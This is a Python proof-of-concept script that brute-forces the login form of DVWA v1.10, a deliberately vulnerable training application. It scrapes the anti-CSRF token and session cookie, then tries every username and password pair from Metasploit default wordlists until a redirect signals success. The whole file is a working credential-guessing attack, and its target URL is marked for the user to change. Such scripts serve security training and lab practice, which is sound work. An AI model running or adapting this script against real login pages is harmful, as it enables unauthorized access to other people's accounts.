#!/usr/bin/env python3
# HTTP POST form PoC with anti-CSRF token
# Target: DVWA v1.10

import requests
import sys
from bs4 import BeautifulSoup

# Variables
target = 'http://www.dvwa.local:42001' ###change this####
user_list = '/usr/share/wordlists/metasploit/http_default_users.txt'
pass_list = '/usr/share/wordlists/metasploit/http_default_pass.txt'

# Value to look for in response header
success = 'index.php'


# Get the anti-CSRF token
def csrf_token():
    try:
        print("\n[i] URL: %s/login.php" % target)

        r = requests.get(
            "{0}/login.php".format(target),
            allow_redirects=False
        )

    except requests.RequestException as e:
        print("\n[!] Failed to connect: %s" % e)
        sys.exit(-1)

    # Extract anti-CSRF token
    soup = BeautifulSoup(r.text, "html.parser")

    token_input = soup.find("input", {"name": "user_token"})

    if token_input is None:
        print("[!] CSRF token not found in response")
        sys.exit(-1)

    user_token = token_input["value"]
    print("[i] user_token: %s" % user_token)

    # Extract session information
    session_id = r.cookies.get("PHPSESSID")
    print("[i] session_id:", session_id)

    return session_id, user_token


# Make the POST request
def url_request(username, password, session_id, user_token):

    data = {
        "username": username,
        "password": password,
        "user_token": user_token,
        "Login": "Login"
    }

    cookie = {
        "PHPSESSID": session_id
    }

    try:
        r = requests.post(
            "{0}/login.php".format(target),
            data=data,
            cookies=cookie,
            allow_redirects=False
        )

    except requests.RequestException as e:
        print("\n[!] Request failed: %s" % e)
        sys.exit(-1)

    # Check response
    if r.status_code not in (301, 302):
        print(
            "\n[!] Unexpected response: %s" % r.status_code
        )
        sys.exit(-1)

    return r.headers.get("Location", "")


# Main loop
def brute_force(user_token, session_id):

    with open(pass_list, encoding="utf-8") as password:
        passwords = password.readlines()

    with open(user_list, encoding="utf-8") as username:
        usernames = username.readlines()

    i = 0

    for PASS in passwords:
        for USER in usernames:

            USER = USER.rstrip('\n')
            PASS = PASS.rstrip('\n')

            i += 1

            print("[i] Try %s: %s // %s" % (i, USER, PASS))

            attempt = url_request(
                USER,
                PASS,
                session_id,
                user_token
            )

            if attempt == success:
                print("\n\n[i] Found!")
                print("[i] Username: %s" % USER)
                print("[i] Password: %s" % PASS)
                return True

    return False


# Get initial CSRF token
session_id, user_token = csrf_token()

# Start the process
brute_force(user_token, session_id)
